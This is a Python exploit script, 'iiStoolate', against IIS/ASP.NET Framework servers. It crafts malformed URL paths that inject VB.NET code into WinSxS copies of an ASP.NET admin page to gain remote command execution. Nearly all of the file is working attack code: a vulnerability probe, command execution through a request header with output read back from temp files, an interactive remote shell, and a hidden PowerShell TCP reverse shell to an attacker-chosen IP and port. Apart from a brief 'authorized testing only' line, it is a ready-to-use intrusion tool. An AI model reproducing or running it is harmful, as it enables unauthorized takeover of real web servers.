#!/usr/bin/env python3
"""iiStoolate — IIS Hell on Eearth

Author: Murat Mehmeti <https://github.com/infinite667>
License: see repo.

Mechanism: WinSxS copies of the ASP.NET Web Administration Tool default.aspx
compile as VB.NET (no @Page language directive), and http.sys legacy path
handling lets a crafted URL segment reach them. The injected Shared Sub New
runs once per compilation, so every request carries a fresh nonce comment.

Modes:
  --check                marker probe (X-NT echoed with hostname)
  --cmd "whoami /all"    run one command, print stdout (stderr to stderr)
  --shell                interactive prompt
  --reverse IP:PORT      detached PowerShell TCP reverse shell

Authorized testing only. Lab use: isolated VM, host-only network.
"""
import argparse
import json
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

try:
    import readline  # noqa: F401
except ImportError:
    pass

AUTHOR = "Murat Mehmeti"
REPO = "https://github.com/infinite667"

CACHE = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".iistoolate.json")

# WinSxS names tried in order; first 200-with-marker wins and is cached.
# Add new builds here.
WINSXS_NAMES = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
)

CMD_HEADER = "X-C"
TOKEN_HEADER = "X-NT"
END_MARKER = "IISTOOLATE-END-%s"

SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    "-._~!$'()*+,;=:@&")

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"

FORBIDDEN = ("/", "?", "\\", "\r", "\n", "\x00", '"')


def pct(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def check_segment(seg):
    for bad in FORBIDDEN:
        if bad in seg:
            raise ValueError("segment contains %r" % bad)
    if len(seg) > 260:
        raise ValueError("segment too long (%d > 260)" % len(seg))


def body_check(token):
    return [
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + "IISTOOLATE:" + RQ + " & HttpContext.Current.Request.Headers("
          + LQ + TOKEN_HEADER + RQ + ") & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
        "r.End",
    ]


def body_spawn():
    return [
        "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" + LQ + "cmd" + RQ
        + ",HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + "))"
        + "With{.UseShellExecute=False}).WaitForExit()",
    ]


def body_read():
    return [
        "Dim r=HttpContext.Current.Response",
        "Dim t=System.IO.Path.GetTempPath",
        "r.WriteFile(t & " + LQ + "o" + RQ + ")",
        "r.WriteFile(t & " + LQ + "e" + RQ + ")",
        "r.End",
    ]


DOTS = 8

def make_path(winsxs, body):
    lines = ([":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
             + body
             + ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"])
    seg = LS.join(lines) + LS + "'" + uuid.uuid4().hex[:8]
    check_segment(seg)
    rel = "Windows/WinSxS/" + winsxs + "/default.aspx"
    depth = 1 + DOTS + len(rel.split("/")) + 1
    return ("/(X(A))/" + pct(seg)
            + "/..." * DOTS + "/" + rel
            + "/" + "s" * 42 + "/..?" + "\\.." * depth + "?x")


def send(host, port, tls, req, timeout, insecure):
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            if insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(req)
        chunks = []
        while True:
            try:
                c = sock.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            chunks.append(c)
        return b"".join(chunks)
    finally:
        sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def request(target, path, headers=None, timeout=30.0, insecure=False):
    u = urlsplit(target)
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)
    tls = u.scheme == "https"
    lines = ["GET " + path + " HTTP/1.1", "Host: " + host,
             "User-Agent: curl/8.5.0", "Accept: */*", "Connection: close"]
    for k, v in (headers or {}).items():
        lines.append(k + ": " + v)
    raw = send(host, port, tls, ("\r\n".join(lines) + "\r\n\r\n").encode(),
               timeout, insecure)
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    status = head.split(b"\r\n", 1)[0].decode("latin-1", "replace")
    return status, body


def load_cache():
    try:
        with open(CACHE) as f:
            return json.load(f)
    except Exception:
        return {}


def save_cache(c):
    try:
        with open(CACHE, "w") as f:
            json.dump(c, f)
    except Exception:
        pass


def _c(text, *codes):
    if not sys.stdout.isatty():
        return text
    return "\033[" + ";".join(map(str, codes)) + "m" + text + "\033[0m"


def info(m): print(_c("[*] ", 36) + m)
def good(m): print(_c("[+] ", 32, 1) + _c(m, 32, 1))
def bad(m):  print(_c("[!] ", 31, 1) + _c(m, 31), file=sys.stderr)


def banner():
    print(_c("""
  _ _ ___ ___ _____ ___   ___  _    _____ ___
 | | |_ _/ __|_   _/ _ \\ / _ \\| |  |_   _/ __|
 |_| || |\\__ \\ | || (_) | (_) | |__  | | \\__ \\
  \\__/|___|___/ |_| \\___/ \\___/|____| |_| |___/

  iiStoolate — IIS Hell on Earth
  by %s <%s>
""" % (AUTHOR, REPO), 36, 1))


def discover(target, names, timeout, insecure):
    token = uuid.uuid4().hex[:8]
    marker = "IISTOOLATE:" + token + ":"
    for name in names:
        status, body = request(target, make_path(name, body_check(token)),
                               {TOKEN_HEADER: token}, timeout, insecure)
        text = body.decode("latin-1", "replace")
        if marker in text:
            host = re.split(r"[\s<>&\"']", text.split(marker, 1)[1], maxsplit=1)[0]
            good("VULNERABLE host=%s" % host)
            info("winsxs=%s" % name)
            return name, host
        code = status.split(" ")[1] if len(status.split(" ")) > 1 else "?"
        info("%-4s %s" % (code, name))
    return None, None


def resolve(target, forced, timeout, insecure):
    if forced:
        return forced, "?"
    cache = load_cache()
    if target in cache:
        info("cache hit: %s" % cache[target])
        return cache[target], "?"
    found = discover(target, WINSXS_NAMES, timeout, insecure)
    if found[0]:
        cache[target] = found[0]
        save_cache(cache)
    return found


def run_cmd(target, winsxs, command, timeout, insecure, retries=3):
    cmdline = ("/c (" + command + ") > %TEMP%\\o 2> %TEMP%\\e & echo "
               + END_MARKER % uuid.uuid4().hex[:6] + ">>%TEMP%\\o")
    status, _ = request(target, make_path(winsxs, body_spawn()),
                        {CMD_HEADER: cmdline}, timeout, insecure)
    code = status.split(" ")[1] if len(status.split(" ")) > 1 else "?"
    if code not in ("200", "500"):
        bad("spawn %s" % status)
        return None
    for _ in range(retries):
        status, body = request(target, make_path(winsxs, body_read()),
                               None, timeout, insecure)
        text = body.decode("latin-1", "replace")
        m = re.search(r"IISTOOLATE-END-[0-9a-f]+", text)
        if m:
            out, _, err = text.partition(m.group(0))
            return out.rstrip("\r\n"), err.strip("\r\n")
        time.sleep(1)
    bad("no marker in readback (%s)" % status)
    return None


def reverse(target, winsxs, endpoint, timeout, insecure):
    host, port = endpoint.rsplit(":", 1)
    ps = ("$c=New-Object Net.Sockets.TCPClient('" + host + "'," + port + ");"
          "$s=$c.GetStream();$b=New-Object byte[] 4096;"
          "while(($n=$s.Read($b,0,4096)) -gt 0){"
          "$o=(iex([Text.Encoding]::ASCII.GetString($b,0,$n)) 2>&1 | Out-String);"
          "$e=[Text.Encoding]::ASCII.GetBytes($o+[char]10);"
          "$s.Write($e,0,$e.Length)}")
    cmdline = '/c start /b powershell -nop -w hid -c "' + ps + '"'
    status, _ = request(target, make_path(winsxs, body_spawn()),
                        {CMD_HEADER: cmdline}, timeout, insecure)
    print("[*] spawn: %s — listener up?" % status)


def shell(target, winsxs, host, timeout, insecure):
    banner()
    ctx = run_cmd(target, winsxs, "whoami & hostname & cd", timeout, insecure)
    who, hname, cwd = "?", host, "C:\\"
    if ctx and ctx[0]:
        parts = [p.strip() for p in ctx[0].splitlines() if p.strip()]
        if len(parts) >= 3:
            who, hname, cwd = parts[0], parts[1], parts[2]
        elif len(parts) == 2:
            who, cwd = parts[0], parts[1]
        elif parts:
            who = parts[0]
    good("shell up as %s on %s" % (who, hname))
    info("cmd.exe; 'cd' is per-request; 'exit' quits")
    prompt = who.split("\\")[-1] + "@" + hname + " " + cwd + " > "
    while True:
        try:
            line = input(prompt)
        except (EOFError, KeyboardInterrupt):
            print(); break
        line = line.strip()
        if not line: continue
        if line in ("exit", "quit"): break
        if ";" in line and '"' not in line and "'" not in line:
            line = line.replace(";", "&")
        t0 = time.time()
        r = run_cmd(target, winsxs, line, timeout, insecure)
        if r:
            out, err = r
            if out: print(out)
            if err: print(_c(err, 33))
        print(_c("(%.1fs)" % (time.time() - t0), 2))


def main():
    ap = argparse.ArgumentParser(
        description="iiStoolate — (authorized use) — by %s <%s>" % (AUTHOR, REPO))
    ap.add_argument("--target", required=True)
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--cmd")
    ap.add_argument("--shell", action="store_true")
    ap.add_argument("--reverse", metavar="IP:PORT")
    ap.add_argument("--winsxs")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--insecure", action="store_true")
    a = ap.parse_args()

    winsxs, host = resolve(a.target, a.winsxs, a.timeout, a.insecure)
    if not winsxs:
        bad("no vulnerable WinSxS page — patched, or not ASP.NET Framework")
        sys.exit(1)
    if a.check:
        sys.exit(0)
    if a.cmd:
        r = run_cmd(a.target, winsxs, a.cmd, a.timeout, a.insecure)
        if r is None: sys.exit(1)
        out, err = r
        if out: print(out)
        if err: print(err, file=sys.stderr)
        sys.exit(0)
    if a.reverse:
        reverse(a.target, winsxs, a.reverse, a.timeout, a.insecure)
        sys.exit(0)
    if a.shell:
        shell(a.target, winsxs, host, a.timeout, a.insecure)
        sys.exit(0)
    ap.error("pick --check / --cmd / --shell / --reverse")


if __name__ == "__main__":
    main()